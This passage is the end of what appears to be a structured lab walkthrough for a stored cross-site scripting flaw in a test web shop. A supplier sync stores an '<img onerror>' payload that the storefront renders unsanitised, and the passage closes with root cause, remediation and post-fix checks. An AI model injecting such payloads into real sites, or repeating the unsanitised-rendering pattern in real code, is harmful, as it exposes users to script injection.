      "request": "POST /api/v1/admin/integrations/supplier/sync HTTP/1.1\nHost: 10.10.10.10:8090\nAuthorization: Bearer <ADMIN_TOKEN>",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"updated\":1,\"details\":[{\"id\":\"SUP-1002\",\"price\":\"79.99\",\"description\":\"<img src=x onerror=alert(1)>\"}]}",
      "expected": "The import reports one updated supplier product (when only SUP-1002 is pending). The new HTML is stored as the product description, while the unit price stays 79.99."
    },
    {
      "title": "Step 4. Confirm stored XSS in the customer browser",
      "explanation": "First query the product to confirm its description includes the HTML. Then open /shop in a fresh browser tab and locate Wireless Headphones. A JSON string alone is not proof of JavaScript execution; the browser alert is the evidence.",
      "request": "GET /api/v1/products/1101 HTTP/1.1\nHost: 10.10.10.10:8090\n\nOpen http://10.10.10.10:8090/shop in the browser",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"product\":{\"id\":1101,\"name\":\"Wireless Headphones\",\"price\":\"79.99\",\"description\":\"<img src=x onerror=alert(1)>\"}}",
      "expected": "The product API returns the unescaped stored HTML, and the storefront renders it as HTML. The browser executes alert(1), displaying 1. The example product response includes only relevant fields."
    }
  ],
  "rootCause": "The store trusts a third-party product feed and persists its description as HTML, then the React storefront renders supplier-controlled values with dangerouslySetInnerHTML without sanitization.",
  "remediation": "Validate supplier payloads, render untrusted descriptions as escaped text (or sanitize with a strict HTML allowlist), and add defense-in-depth CSP. Keep price validation and other supplier integrity checks.",
  "afterFix": "After saving and synchronizing the same supplier description, GET /api/v1/products/1101 may return safe text or sanitized markup, but opening /shop must never execute JavaScript from that description."
}
};
